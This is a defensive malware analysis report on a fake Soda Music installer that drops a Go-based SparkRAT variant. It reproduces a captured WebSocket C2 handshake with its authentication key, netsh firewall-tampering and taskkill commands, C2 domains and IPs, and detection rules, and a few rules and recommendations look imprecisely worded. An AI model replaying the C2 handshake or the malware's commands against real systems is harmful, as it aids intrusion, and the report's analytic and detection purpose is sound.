# Threat Intelligence & Malware Analysis Report: Trojanized `SodaMusic_x64.exe` (Go SparkRAT Variant)








> **Primary Sample SHA-256:** `d2aef63a9e98e4d6c42b926300b742f3a5fceec96c902390b33398d424135e92`  
> **Suspected Payload Family:** Rebranded/Extended **SparkRAT** (Go WebSocket C2)  
> **Attribution Note:** China-nexus / Chinese-speaking operator cluster; frequently tagged *SilverFox* / *ValleyRAT* in public feeds due to overlapping TTPs.

---

## Table of Contents

1. [Executive Summary & Assessment](#1-executive-summary--assessment)
2. [Sample Identification & Static Artifacts](#2-sample-identification--static-artifacts)
3. [Execution Chain & Behavioral Analysis](#3-execution-chain--behavioral-analysis)
4. [Network & Protocol Reverse Engineering](#4-network--protocol-reverse-engineering)
5. [OSINT, Infrastructure Pivoting & Attribution](#5-osint-infrastructure-pivoting--attribution)
6. [Indicators of Compromise (IOCs)](#6-indicators-of-compromise-iocs)
7. [False-Positive Hygiene & Sandbox Artifacts (Do Not Block)](#7-false-positive-hygiene--sandbox-artifacts-do-not-block)
8. [Detection Engineering (Sigma, YARA, Suricata)](#8-detection-engineering-sigma-yara-suricata)
9. [Logging, Telemetry & Hardening Recommendations](#9-logging-telemetry--hardening-recommendations)
10. [Analytical Limitations & Next Steps](#10-analytical-limitations--next-steps)
11. [References](#11-references)
12. [Tags & GitHub Repository Topics](#12-tags--github-repository-topics)

---

## 1. Executive Summary & Assessment

On December 22, 2026, a 145.61 MB unsigned Windows installer masquerading as **Soda Music** (*汽水音乐*, a ByteDance desktop audio client) was analyzed across behavioral telemetry, static metadata, decrypted network traces, and open-source threat intelligence.

The installer wraps an **InnoSetup / Delphi** dropper containing both a legitimate Nullsoft NSIS Soda Music installation package and a multi-component execution stage written to `C:\Drivers\`. During runtime, the sample drops a 64-bit console executable (`Y2Tg2jr0.exe`), a disguised companion DLL (`.7iiv0`), and a PNG asset disguised under a randomized extension (`.DLa`), modifies Windows Firewall inbound rules via `netsh.exe`, performs remote-process manipulation, and establishes an authenticated **WebSocket command-and-control (C2)** session over TLS (`101 Switching Protocols`) to `bn.ijnuesd.com/ws`.

| Assessment Dimension | Finding | Confidence |
|---|---|---|
| **Maliciousness** | Confirmed malicious installer behavior, firewall tampering, process manipulation, and active C2 session | **High** |
| **Payload Family** | Go-based **SparkRAT** variant using custom `X-Auth-Ver` / `X-Nonce` / `X-Sign` / `X-Ts` WebSocket auth headers | **Moderate–High** |
| **Infrastructure Cluster** | Linked to active December 2026 cluster on `AS201106` (`45.150.167.131`) alongside `Eyy_x64.exe` and earlier `SodaMusic_x64.exe` (`6dba980f...`) | **High** |
| **Threat Actor Attribution** | Operational similarity to **SilverFox** lures/delivery; **insufficient code-level proof** to confirm a specific SilverFox subgroup | **Low–Moderate** |

> [!IMPORTANT]
> **Security Takeaway — Avoid Label Bias:** Public repositories tag this cluster as *SilverFox* and *ValleyRAT*. However, network handshake artifacts (`User-Agent: Go-http-client/1.1` + `UUID` + `Key` on `/ws`) point directly to a **Go-based SparkRAT derivative**, not classic C++ ValleyRAT. Always validate community tags against protocol-level and binary evidence before tuning EDR detections or executive briefings.

---

## 2. Sample Identification & Static Artifacts

### Primary Sample Metadata

| Attribute | Value |
|---|---|
| **File Name** | `SodaMusic_x64.exe` |
| **File Type** | `PE32 executable for MS Windows 6.01 (GUI), Intel i386, 10 sections` (`InnoSetup` / `Embarcadero Delphi 11.x Alexandria`) |
| **File Size** | `152,683,437` bytes (`145.61 MB`) |
| **Digital Signature** | Unsigned |
| **First Seen (UTC)** | `2026-12-22 16:23:27 UTC` |
| **SHA-256** | `d2aef63a9e98e4d6c42b926300b742f3a5fceec96c902390b33398d424135e92` |
| **SHA-1** | `d16191d87e78ac42dde69ad3dd2b6885697c633e` |
| **MD5** | `5cfa0faf00a9990fd1a5daa1a6ed5b81` |
| **SSDeep** | `3145728:VxdbikFnHxfLIZdDXA/uiA9coYysRAJOio1KMenf+x6DsL:DYzDXA/uJVDBJKQzmx6IL` |
| **Imphash** | `1b08038592ae0116db16432635820f8f` *(InnoSetup/Delphi stub — see warning below)* |
| **Vhash** | `0180a6666d5c0d5d151c006016z699zfaz1fz2` |
| **Authentihash** | `7757be0775b018ee00efec1cc8f2ab9e5f3940bba241c168f0d80179c5bf940b` |
| **TLSH** | `T11878332272CBA53EFD071634A63A1508983FB6B0F54B4E9689A04D6ECD386502D3FF57` |

### Overlay & Deception Artifacts

- **PE Overlay:** Starts at offset `751104`, size `151,932,333` bytes (**~99.5%** of total file size), entropy `~8.0`, overlay MD5 `505ea27e7e6170d315b22baced67d018`.
- **Forged Version Info:** Claims publisher `Westgate Systems`, product `System Diagnostic Client`, version `9.8.30.4732` — contradicting the Chinese Soda Music (*汽水音乐*) UI.
- **Leftover Builder/Decoy String:** InnoSetup window renders `"Please wait while Setup installs mtstore on your computer."`, exposing a reused installer template (`mtstore`).
- **Spoofed Official AppId:** Writes uninstall metadata using `{87285ABF-B326-46A4-B8BD-FFDD150917DE}_IS1`, which matches the **legitimate ByteDance Soda Music AppId** recorded in Microsoft's official `winget-pkgs` manifest.

> [!WARNING]
> **Security Takeaway — The Imphash Trap:** Pivoting on `Imphash: 1b08038592ae0116db16432635820f8f` surfaces an unrelated sample tagged `WARDENStealer` alongside `sparkrat` tags (`edb99e7b...`). Because Delphi/InnoSetup stubs share nearly identical import tables, **never attribute a payload family on Imphash alone**. Use overlay entropy, dropped artifact layouts, and C2 protocol markers instead.

---

## 3. Execution Chain & Behavioral Analysis

The primary stub (`SodaMusic_x64.tmp`, PID `8780`) unpacks four temporary files under `C:\Drivers\` and renames them via `MoveFileW` — definitively resolving the origin of `Y2Tg2jr0.exe` and its companion components:

```mermaid
flowchart TD
    A["SodaMusic_x64.exe<br/>(Unsigned InnoSetup / Delphi Wrapper)"] --> B["SodaMusic_x64.tmp (PID 8780)"]
    B -->|"MoveFileW"| C["C:\\Drivers\\5Wqx00T\\is-9EIV8.tmp<br/>➜ Y2Tg2jr0.exe (PE32+ x64 Console)"]
    B -->|"MoveFileW"| D["C:\\Drivers\\5Wqx00T\\is-U8SME.tmp<br/>➜ v6SNr\\.7iiv0 (PE32+ x64 DLL)"]
    B -->|"MoveFileW"| E["C:\\Drivers\\5SPupU\\is-VEGRM.tmp<br/>➜ installer.exe (NSIS Soda Music Decoy)"]
    B -->|"MoveFileW"| F["C:\\Drivers\\NCJd9Gdsy\\is-BEFC3.tmp<br/>➜ 9d8hlnYVce\\.DLa (256×256 RGBA PNG)"]
    C --> G["Writes drivers.dat / drivers.dat.0<br/>Mutex: RySfoFEEmCzJeQbOHGJMgFEz"]
    C --> H["DoH Lookup ➜ bn.ijnuesd.com<br/>Go WebSocket C2 (/ws → 101)"]
    E --> I["netsh.exe Allow TCP/UDP 'SodaMusic'<br/>Legit Telemetry ➜ mcs.zijieapi.com"]
    E --> J["taskkill /F /IM Y2Tg2jr0.exe /T<br/>(Multiple PID Termination Attempts)"]
```

### Key Runtime Observations

| Stage / Component | Behavior Observed |
|---|---|
| `is-9EIV8.tmp` → `Y2Tg2jr0.exe` | 64-bit console PE (6 sections); matched **Djb2 hash** and **Zlib** compression signatures. Spawned across PIDs `4516`, `6760`, `8912`, and `9152` — all triggering **PEB traversal** detections. Marked *clean* by static AV scanners, explaining why no public SHA-256 exists in extracted-file lists. |
| `is-U8SME.tmp` → `v6SNr\.7iiv0` | 64-bit DLL (7 sections) disguised with random extension `.7iiv0`. Contains XOR decoding loops at offsets `4590592` and `4590656`. |
| `is-BEFC3.tmp` → `9d8hlnYVce\.DLa` | `256×256` 8-bit RGBA PNG disguised as `.DLa`. Mirrors the **PNG carrier / steganographic loader** pattern documented in iZOOlogic's *Operation Ledger Notice* SparkRAT campaign. |
| `C:\Drivers\drivers.dat` & `.0` | High-entropy state/configuration files written by `Y2Tg2jr0.exe` (PID `9152`). |
| `installer.exe` (PID `5756`) | Adds inbound Windows Firewall allow rules (`TCP` & `UDP`) named `SodaMusic` via `netsh.exe`, triggers `NtQueueApcThread`, and runs repeated `taskkill.exe /F /IM Y2Tg2jr0.exe /T` commands. |
| **Mutex Artifacts** | Malicious/custom: `\BaseNamedObjects\RySfoFEEmCzJeQbOHGJMgFEz` and `#setup`; `waitfor.exe` (PID `7320`): `\BaseNamedObjects\PP_7320`; legitimate Soda Music installer: `SodaMusic_Mutex_Install` and `SodaMusic_Mutex_UnInstall`. |
| **Registry Modifications** | `HKCU\SOFTWARE\MICROSOFT\WINDOWS\CURRENTVERSION\UNINSTALL\{87285ABF-B326-46A4-B8BD-FFDD150917DE}_IS1` (`PUBLISHER: "Beijing Douyin Technology Co., Ltd."`, `DISPLAYVERSION: "3.9.0"`), `HKCU\SOFTWARE\BYTEDANCE\SODA MUSIC`, and `ZoneMap` flags (`PROXYBYPASS`, `INTRANETNAME`, `UNCASINTRANET`, `AUTODETECT`). |

> [!TIP]
> **Security Takeaway — Monitor `C:\Drivers\` & Random-Extension PEs:** Threat actors routinely drop installers into pseudo-system directories like `C:\Drivers\` and rename DLLs/PNGs to random hidden-looking extensions (`.7iiv0`, `.DLa`) to evade extension-based allowlisting and casual triage. Hunt for **PE magic bytes (`MZ`)** loaded from non-standard extensions.

---

## 4. Network & Protocol Reverse Engineering

The defining technical artifact of this investigation is the decrypted WebSocket upgrade request to `bn.ijnuesd.com/ws`. Its structure proves the C2 client is compiled in **Go (Golang)** — directly refuting earlier assumptions of classic C++ `libwebsockets`.

```mermaid
sequenceDiagram
    participant Victim as Y2Tg2jr0.exe (Go Client)
    participant DoH as DNS-over-HTTPS Resolver
    participant C2 as bn.ijnuesd.com (TLS / WS)

    Note over Victim,DoH: 2026-12-22 16:25:56 UTC
    Victim->>DoH: DoH MX Query (/dns-query) for bn.ijnuesd.com
    DoH-->>Victim: CNAME → q3bhv5kd.lgctufs... (TTL 300)

    Note over Victim,C2: 2026-12-22 16:25:57 UTC (X-Ts: 1797956757 — +1s)
    Victim->>C2: TLS ClientHello (JA3: 35ffbe2daba5f224631a493c243351ec)
    C2-->>Victim: Short-term SSL Cert (13 days old / 89-day validity)
    Victim->>C2: GET /ws HTTP/1.1<br/>UA: Go-http-client/1.1<br/>UUID, Key, X-Ts, X-Nonce, X-Auth-Ver: 1, X-Sign
    C2-->>Victim: HTTP/1.1 101 Switching Protocols
```

### Captured WebSocket Upgrade Request

```http
GET /ws HTTP/1.1
Host: bn.ijnuesd.com
User-Agent: Go-http-client/1.1
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Key: 7Is7jkApW86kdZ5eIAWsuA==
Sec-WebSocket-Version: 13
UUID: 2874fe3a72a3923e09b47a10fc98b35d
X-Ts: 1797956757
X-Nonce: fcaa43caf9f94ac1cd23a31d659ef913
Key: 76ec7785804aa9a7c47d8769ad1a85eb687f006d888daa092bb361aa6c67c695
X-Auth-Ver: 1
X-Sign: 6ca8b6937893792a79cd4c76c9b20e4d97b8a5e0bb82e1c2f81f3705f34a3e1
```

### Key Protocol Insights

- **Exact Timing Correlation:** Unix epoch `X-Ts: 1797956757` decodes to **`2026-12-22 16:25:57 UTC`**, exactly **1 second** after the `16:25:56 UTC` DNS-over-HTTPS query for `bn.ijnuesd.com`.
- **Signed Authentication Envelope:** Standard SparkRAT sends `UUID` and `Key` over `/ws` with `Go-http-client/1.1`. This build extends the handshake with replay-resistant HMAC-style fields (`X-Auth-Ver: 1`, `X-Ts`, `X-Nonce`, `X-Sign`).
- **TLS Posture:** `bn.ijnuesd.com` presented a newly issued, short-term certificate (**13 days old**, **89-day lifetime**), paired with Go client JA3 fingerprint **`35ffbe2daba5f224631a493c243351ec`**.
- **DoH Response Pivot:** The decrypted DoH hex payload returned a `CNAME` record (`TTL 300`) redirecting to `q3bhv5kd.lgctufs...` (second label truncated at 7 of 11 characters in the export).

> [!TIP]
> **Security Takeaway — TLS Inspection Beats Domain Blocklists:** Domain rotation (`bn.ijnuesd.com` → `nh.nbu4hr.com` → `sx.nuihuw.com`) takes minutes. What remains stable across builds is the **Go `Upgrade: websocket` handshake on `/ws` carrying custom `X-Auth-Ver` / `X-Nonce` / `X-Sign` headers** and the JA3 fingerprint. Enforce TLS inspection for outbound non-browser `Go-http-client` traffic.

---

## 5. OSINT, Infrastructure Pivoting & Attribution

Cross-referencing static, behavioral, and network artifacts against open-source reporting connects this sample to a broader late-2026 **SparkRAT** delivery cluster operating on rented VPS infrastructure:

```mermaid
graph LR
    S1["SodaMusic_x64.exe<br/>d2aef63a... (2026-12-22)"] --> D1["bn.ijnuesd.com"]
    S2["SodaMusic_x64.exe<br/>6dba980f... (2026-12-02)"] --> D2["nh.nbu4hr.com"]
    S3["Eyy_x64.exe<br/>(2026-12-06, CyberFortress)"] --> D2
    D2 --> IP1["45.150.167.131<br/>AS201106 (Spartan Host)"]
    S1 -.->|"Shared ASN / Subnet"| IP2["45.150.167.82<br/>AS201106 (Spartan Host)"]
    IP1 --> SD1["66645.my & aqtxecqc.beer"]
    S4["edb99e7b...<br/>(2026-12-19, MalwareBazaar)"] -.->|"Shared Imphash<br/>InnoSetup/Delphi Stub"| S1
    AC["Acronis Report<br/>(Sep 2026, SparkRAT)"] --> D3["sx.nuihuw.com"]
```

### Related Cluster Samples

| Sample / Campaign | Date | Observed Artifact / Infrastructure |
|---|---|---|
| `d2aef63a...` *(This report)* | `2026-12-22` | `SodaMusic_x64.exe`, `bn.ijnuesd.com/ws`, `Go-http-client/1.1`, `X-Auth-Ver: 1` |
| `edb99e7b...` *(MalwareBazaar)* | `2026-12-19` | Tagged `installer sparkrat rat auto-sch delphi inno websocket`; shares stub Imphash `1b08038592ae0116db16432635820f8f` |
| `Eyy_x64.exe` *(CyberFortress)* | `2026-12-06` | Connects on `443/tcp` to **`45.150.167.131`** (`nh.nbu4hr.com`); same DoH resolvers (`223.5.5.5`, `1.0.0.1`, `1.1.1.1`) |
| `6dba980f...` *(MalwareBazaar / LGSRC)* | `2026-12-02` | Earlier `SodaMusic_x64.exe` contacting **`nh.nbu4hr.com`** |
| *Operation Ledger Notice* *(iZOOlogic)* | `2026-09-09` | Rebranded SparkRAT inside 10-section 32-bit Delphi/InnoSetup wrapper using **EXE + DLL + PNG steganography carrier** |
| Cambodia Lure Cluster *(Acronis)* | `2026-08-26` | SparkRAT C2 `sx.nuihuw.com` (backup `nuihuw.top`); explicitly noted operational similarity to SilverFox without confirmed code overlap |

### Domain-Naming Pattern

Consistent generator pattern observed across independent C2 endpoints:
- `bn.ijnuesd.com` (Dec 22, 2026)
- `nh.nbu4hr.com` (Dec 2 & Dec 6, 2026)
- `sx.nuihuw.com` (Sep 2026)

Pattern: **`<2 lowercase letters>.<6–7 lowercase alphanumeric chars>.com`**

### Attribution Assessment

- **Geographic / Linguistic Nexus:** Chinese-language lure branding (`汽水音乐`), shared infrastructure links to `baidudns3133.top` CNAMEs (`aqtxecqc.beer`), and use of Chinese public DoH resolvers (`dns.alidns.com` / `223.5.5.5`) indicate a **China-nexus / Chinese-speaking operator environment** (likely targeting Chinese-speaking users or regional enterprises).
- **Group Attribution:** Although public feeds label these hashes *SilverFox* (*银狐*), both Acronis and this investigation lack direct code reuse linking this Go SparkRAT build to a verified core SilverFox operator. Track this activity as a **suspected SparkRAT-based cluster with SilverFox-like delivery TTPs** rather than making a definitive nation-state or group claim.

> [!NOTE]
> **Security Takeaway — Separate Infrastructure from Intent:** Using `AS201106` (Spartan Host Ltd), Chinese lures, or Alibaba DoH (`223.5.5.5`) is **not** proof of nation-state sponsorship. Commercial VPS hosting and popular domestic software lures are standard across financially motivated e-crime and grey-market RAT operators alike.

---

## 6. Indicators of Compromise (IOCs)

### File & Hash IOCs

| Type | Indicator | Notes |
|---|---|---|
| `SHA-256` | `d2aef63a9e98e4d6c42b926300b742f3a5fceec96c902390b33398d424135e92` | Primary sample (`SodaMusic_x64.exe`) |
| `SHA-1` | `d16191d87e78ac42dde69ad3dd2b6885697c633e` | Primary sample |
| `MD5` | `5cfa0faf00a9990fd1a5daa1a6ed5b81` | Primary sample |
| `Overlay MD5` | `505ea27e7e6170d315b22baced67d018` | High-entropy ~99.5% overlay |
| `SHA-256` | `6dba980f4b3d5579a0f5e633271ab2e2bf45985993c287a90a8c06ef59f3c59c` | Related Dec 2 `SodaMusic_x64.exe` |
| `SHA-256` | `edb99e7b02dc7d6fbe129060a9795b52ff535e9876eed0cb94b0f6967231c086` | Related Dec 19 InnoSetup/SparkRAT sample |
| `File Path` | `C:\Drivers\5Wqx00T\Y2Tg2jr0.exe` | Renamed from `is-9EIV8.tmp` |
| `File Path` | `C:\Drivers\5Wqx00T\v6SNr\.7iiv0` | Renamed from `is-U8SME.tmp` (x64 DLL) |
| `File Path` | `C:\Drivers\NCJd9Gdsy\9d8hlnYVce\.DLa` | Renamed from `is-BEFC3.tmp` (PNG carrier) |
| `File Path` | `C:\Drivers\drivers.dat` | High-entropy state/config file |
| `File Path` | `C:\Drivers\drivers.dat.0` | High-entropy state/config file |

### Host Artifacts (Mutexes & Decoy Strings)

| Type | Indicator |
|---|---|
| `Mutex` | `\BaseNamedObjects\RySfoFEEmCzJeQbOHGJMgFEz` |
| `Mutex` | `\BaseNamedObjects\RySfoFEEmCzJeQbOHGJMgFEz#setup` |
| `Mutex` | `\BaseNamedObjects\PP_7320` *(observed on `waitfor.exe`)* |
| `Decoy String` | `Please wait while Setup installs mtstore on your computer.` |

### Network & TLS IOCs

| Type | Indicator | Context |
|---|---|---|
| `Domain` | `bn.ijnuesd.com` / `ijnuesd.com` | Active WebSocket C2 (`/ws`, 101 Switching Protocols) |
| `Domain` | `ivtiwj.cc` | Flagged malicious domain contacted during execution |
| `Domain` | `nh.nbu4hr.com` | Shared cluster C2 (`6dba980f...` & `Eyy_x64.exe`) |
| `Domain` | `sx.nuihuw.com` | Related SparkRAT cluster C2 (Acronis) |
| `Domain` | `66645.my` | Passive DNS pivot on `AS201106` |
| `Domain` | `aqtxecqc.beer` | Passive DNS pivot (`CNAME r8ejnqs3.asia.baidudns3133.top`) |
| `IPv4` | `45.150.167.131` | `AS201106` (`Spartan Host Ltd`), `nh.nbu4hr.com` |
| `IPv4` | `45.150.167.82` | `AS201106` (`Spartan Host Ltd`) |
| `JA3` | `35ffbe2daba5f224631a493c243351ec` | Go WebSocket TLS client fingerprint |
| `Header Key` | `76ec7785804aa9a7c47d8769ad1a85eb687f006d888daa092bb361aa6c67c695` | Static/build-level auth `Key:` header |

---

## 7. False-Positive Hygiene & Sandbox Artifacts (Do Not Block)

> [!CAUTION]
> **Exclude the following benign vendor telemetry and sandbox instrumentation artifacts from blocklists and automated SIEM alerts.**

| Artifact | Actual Origin |
|---|---|
| `mcs.zijieapi.com/v1/json`, `api.toutiaoapi.com`, `maliva-mcs.byteoversea.com`, `www.qishui.com/downloadopen` | Legitimate ByteDance / Soda Music installer telemetry and update endpoints |
| `SodaMusic_Mutex_Install`, `SodaMusic_Mutex_UnInstall` | Legitimate Soda Music NSIS installer mutexes |
| `{87285ABF-B326-46A4-B8BD-FFDD150917DE}_IS1` | Legitimate ByteDance Soda Music AppId (verified in `winget-pkgs`) |
| `rapidssl.com/mitmproxy-...`, `SSLKEYLOGFILE`, `CURL_CA_BUNDLE` (`.mitmproxy`) | Hybrid Analysis TLS interception environment variables |
| `Let's Encrypt YR2`, `GlobalSign`, `DigiCert`, `SSL.com`, `TrustAsia` | System / TLS certificate chain entries (not code-signing certs for the PE) |
| `1.1.1.1`, `1.0.0.1`, `223.5.5.5` (`dns.alidns.com`, `cloudflare-dns.com`) | Public DoH resolvers (monitor unexpected direct app-level DoH; do not blindly block) |

---

## 8. Detection Engineering (Sigma, YARA, Suricata)

All rules map strictly to high-level tactics: **Execution**, **Defense Evasion**, and **Command and Control**.

&lt;details open&gt;
&lt;summary&gt;&lt;b&gt;Sigma Rules (3 rules — Click to collapse)&lt;/b&gt;&lt;/summary&gt;

```yaml
title: Suspicious Installer Dropping Executable and Disguised Files in C:\Drivers
id: 6d4e2a10-8b3f-4f91-9e12-1a2b3c4d5e01
status: experimental
description: Detects suspicious installer activity creating or renaming temporary files to executables or disguised assets inside C:\Drivers.
date: 2026/12/22
tags:
    - attack.execution
    - attack.defense_evasion
logsource:
    category: file_event
    product: windows
detection:
    selection_path:
        TargetFilename|startswith: 'C:\Drivers\'
    selection_artifacts:
        TargetFilename|endswith:
            - '\Y2Tg2jr0.exe'
            - '\.7iiv0'
            - '\.DLa'
            - '\drivers.dat'
            - '\drivers.dat.0'
    condition: selection_path and selection_artifacts
level: high
```

```yaml
title: Suspicious SodaMusic Firewall Modification and Taskkill Activity
id: 7e5f3b21-9c40-4a02-af23-2b3c4d5e6f02
status: experimental
description: Detects netsh firewall allow rules for SodaMusic or forced termination of Y2Tg2jr0.exe observed during execution.
date: 2026/12/22
tags:
    - attack.defense_evasion
logsource:
    category: process_creation
    product: windows
detection:
    selection_firewall:
        Image|endswith: '\netsh.exe'
        CommandLine|contains|all:
            - 'advfirewall firewall add rule'
            - 'SodaMusic'
    selection_kill:
        Image|endswith: '\taskkill.exe'
        CommandLine|contains: 'Y2Tg2jr0.exe'
    condition: selection_firewall or selection_kill
level: high
```

```yaml
title: Suspicious SparkRAT-Style Custom Mutex Creation
id: 8f604c32-ad51-4b13-b034-3c4d5e6f7003
status: experimental
description: Detects creation of the custom mutex observed in the Y2Tg2jr0.exe execution chain.
date: 2026/12/22
tags:
    - attack.execution
logsource:
    category: pipe_created
    product: windows
detection:
    selection:
        PipeName|contains:
            - 'RySfoFEEmCzJeQbOHGJMgFEz'
    condition: selection
level: high
```

&lt;/details&gt;

&lt;details open&gt;
&lt;summary&gt;&lt;b&gt;YARA Rules (2 rules — Click to collapse)&lt;/b&gt;&lt;/summary&gt;

```yara
rule MAL_SodaMusic_InnoSetup_Dropper {
    meta:
        description = "Detects the trojanized SodaMusic InnoSetup installer wrapper and related static artifacts"
        date = "2026-12-22"
        reference_sha256 = "d2aef63a9e98e4d6c42b926300b742f3a5fceec96c902390b33398d424135e92"
        tactics = "Execution, Defense Evasion"
    strings:
        $meta1 = "Westgate Systems" wide ascii
        $meta2 = "System Diagnostic Client" wide ascii
        $decoy = "Please wait while Setup installs mtstore on your computer." wide ascii
        $app1  = "SodaMusic_Mutex_Install" wide ascii
        $app2  = "87285ABF-B326-46A4-B8BD-FFDD150917DE" wide ascii
        $drop1 = "Y2Tg2jr0.exe" wide ascii
        $drop2 = "drivers.dat" wide ascii
    condition:
        uint16(0) == 0x5A4D and
        (
            ($meta1 and $meta2) or
            $decoy or
            (any of ($app*) and any of ($drop*))
        )
}

rule MAL_Go_SparkRAT_Y2Tg2jr0_Artifacts {
    meta:
        description = "Detects runtime strings, custom mutex, and WebSocket auth headers associated with the Go SparkRAT variant"
        date = "2026-12-22"
        tactics = "Execution, Command and Control"
    strings:
        $mtx1 = "RySfoFEEmCzJeQbOHGJMgFEz" wide ascii
        $mtx2 = "RySfoFEEmCzJeQbOHGJMgFEz#setup" wide ascii
        $hdr1 = "X-Auth-Ver" ascii
        $hdr2 = "X-Nonce" ascii
        $hdr3 = "X-Sign" ascii
        $hdr4 = "Go-http-client/1.1" ascii
        $c2_1 = "bn.ijnuesd.com" ascii
        $c2_2 = "nh.nbu4hr.com" ascii
        $c2_3 = "ivtiwj.cc" ascii
        $c2_4 = "sx.nuihuw.com" ascii
        $key  = "76ec7785804aa9a7c47d8769ad1a85eb687f006d888daa092bb361aa6c67c695" ascii
    condition:
        any of ($mtx*) or
        $key or
        (3 of ($hdr*) and any of ($c2_*))
}
```

&lt;/details&gt;

&lt;details open&gt;
&lt;summary&gt;&lt;b&gt;Suricata Rules (8 rules — Click to collapse)&lt;/b&gt;&lt;/summary&gt;

```suricata
# Go WebSocket C2 handshake with custom signed auth headers (requires TLS inspection on HTTPS)
alert http any any -> any any (msg:"MALWARE SparkRAT Variant Go WebSocket C2 Handshake"; flow:established,to_server; http.method; content:"GET"; http.uri; content:"/ws"; startswith; http.user_agent; content:"Go-http-client/1.1"; http.header; content:"Upgrade|3a| websocket"; nocase; content:"X-Auth-Ver|3a|"; content:"X-Nonce|3a|"; content:"X-Sign|3a|"; classtype:trojan-activity; sid:9100001; rev:1;)

# TLS JA3 fingerprint of the Go WebSocket client
alert tls any any -> any any (msg:"MALWARE Suspicious Go WebSocket C2 JA3 Fingerprint"; flow:established,to_server; ja3.hash; content:"35ffbe2daba5f224631a493c243351ec"; classtype:trojan-activity; sid:9100002; rev:1;)

# Known cluster C2 domains in TLS SNI
alert tls any any -> any any (msg:"MALWARE Known SodaMusic/SparkRAT Cluster Domain (ijnuesd.com)"; flow:established,to_server; tls.sni; content:"ijnuesd.com"; endswith; classtype:trojan-activity; sid:9100003; rev:1;)
alert tls any any -> any any (msg:"MALWARE Known SodaMusic/SparkRAT Cluster Domain (nbu4hr.com)"; flow:established,to_server; tls.sni; content:"nbu4hr.com"; endswith; classtype:trojan-activity; sid:9100004; rev:1;)
alert tls any any -> any any (msg:"MALWARE Known SodaMusic/SparkRAT Cluster Domain (ivtiwj.cc)"; flow:established,to_server; tls.sni; content:"ivtiwj.cc"; endswith; classtype:trojan-activity; sid:9100005; rev:1;)
alert tls any any -> any any (msg:"MALWARE Known SparkRAT Cluster Domain (nuihuw.com)"; flow:established,to_server; tls.sni; content:"nuihuw.com"; endswith; classtype:trojan-activity; sid:9100006; rev:1;)

# Static auth key header observed in decrypted request
alert http any any -> any any (msg:"MALWARE SparkRAT Variant Static Auth Key Header"; flow:established,to_server; http.header; content:"76ec7785804aa9a7c47d8769ad1a85eb687f006d888daa092bb361aa6c67c695"; classtype:trojan-activity; sid:9100007; rev:1;)

# Connections to shared AS201106 cluster IPs
alert ip any any -> [45.150.167.131,45.150.167.82] 443 (msg:"MALWARE Connection to Known SodaMusic/Eyy_x64 Shared C2 IP"; flow:established,to_server; classtype:trojan-activity; sid:9100008; rev:1;)
```

&lt;/details&gt;

---

## 9. Logging, Telemetry & Hardening Recommendations

| Layer | Actionable Configuration | Why It Matters |
|---|---|---|
| **Endpoint (Sysmon / EDR)** | Log process creation with full command lines, file creation/rename inside `C:\Drivers\`, and image loads with non-standard extensions (e.g. `.7iiv0`, `.DLa`). | Catches `MoveFileW` staging, `netsh.exe` firewall tampering, and `taskkill` loops before C2 establishment. |
| **Network (DNS / DoH)** | Restrict outbound HTTPS (`443/tcp`) to known public DoH resolvers (`1.1.1.1`, `1.0.0.1`, `223.5.5.5`) from user endpoints; route all lookups through internal DNS. | Prevents silent C2 resolution bypassing corporate DNS sinkholes. |
| **Proxy / TLS Inspection** | Enable SSL inspection for non-browser User-Agents (`Go-http-client/*`) initiating `Upgrade: websocket` requests, and alert on newly issued (<30 days) short-term certificates. | Unlocks Suricata `sid:9100001` & `sid:9100007` and exposes signed Go RAT handshakes. |
| **Application Control** | Block execution of **unsigned installers** larger than 100 MB running from `%TEMP%`, `%USERPROFILE%\Downloads`, or `C:\Drivers\` via WDAC / AppLocker. | Stops oversized InnoSetup/Delphi overlay wrappers engineered to dodge AV upload limits. |
| **Firewall Policy** | Alert on local inbound allow rules added programmatically via `netsh advfirewall` outside managed software-deployment accounts. | Eliminates silent exposure opened by trojanized installers. |

---

## 10. Analytical Limitations & Next Steps

1. **Unrecovered Binaries:** Neither the original `Y2Tg2jr0.exe` (`is-9EIV8.tmp`) nor `v6SNr\.7iiv0` (`is-U8SME.tmp`) hashes were included in public sandbox extracted-file summaries. Static reverse engineering of these two binaries is required to confirm AES/XOR configuration decryption and verify whether `9d8hlnYVce\.DLa` holds steganographic shellcode.
2. **Truncated DoH CNAME:** The decrypted DoH hex response truncates `q3bhv5kd.lgctufs...` at character 7 of the second label.
3. **Encrypted WebSocket Payloads:** While the HTTP `101 Switching Protocols` upgrade is confirmed, post-upgrade binary WebSocket frames were not fully decoded in this dataset.
4. **Recommended Next Actions:** Acquire `is-9EIV8.tmp`, `is-U8SME.tmp`, and `is-BEFC3.tmp` inside an isolated lab, dump memory after `Y2Tg2jr0.exe` completes unpacking, and verify exact C2 command handlers against the public SparkRAT codebase.

---

## 11. References

- [Hybrid Analysis / Falcon Sandbox Report (`d2aef63a9e98e4d6c42b926300b742f3a5fceec96c902390b33398d424135e92`)](https://hybrid-analysis.com/sample/d2aef63a9e98e4d6c42b926300b742f3a5fceec96c902390b33398d424135e92/6b2aa3f3bc4392b3390c1eec)
- [MalwareBazaar — Related `SodaMusic_x64.exe` (`6dba980f...`)](https://bazaar.abuse.ch/sample/6dba980f4b3d5579a0f5e633271ab2e2bf45985993c287a90a8c06ef59f3c59c/)
- [MalwareBazaar — Related SparkRAT / InnoSetup sample (`edb99e7b...`)](https://bazaar.abuse.ch/sample/edb99e7b02dc7d6fbe129060a9795b52ff535e9876eed0cb94b0f6967231c086)
- [CyberFortress — `Eyy_x64.exe` (`45.150.167.131` / `nh.nbu4hr.com`)](https://cyber-fortress.com/docs/result/index.php?id=6b15a20af1b7067be08c8570)
- [iZOOlogic — *Operation Ledger Notice: Rebranded SparkRAT Delivered Through an Image-Carried In-Memory Loader Chain*](https://izoologic.com/threat-advisory/operation-ledger-notice-rebranded-sparkrat-delivered-through-an-image-carried-in-memory-loader-chain/)
- [Acronis Threat Research Unit — *Cambodia-focused cluster uses multi-stage infection chain (SparkRAT)*](https://www.acronis.com/en/tru/posts/cambodia-focused-cluster-uses-multi-stage-infection-chain-with-localized-lures/)
- [Microsoft `winget-pkgs` — Official ByteDance Soda Music manifest (`{87285ABF-B326-46A4-B8BD-FFDD150917DE}_is1`)](https://github.com/microsoft/winget-pkgs/blob/master/manifests/b/ByteDance/SodaMusic/3.1.2/ByteDance.SodaMusic.installer.yaml)
- [LGSRC (`Lingggao/LGSRC`)](https://github.com/Lingggao/LGSRC)

---

## 12. Tags & GitHub Repository Topics

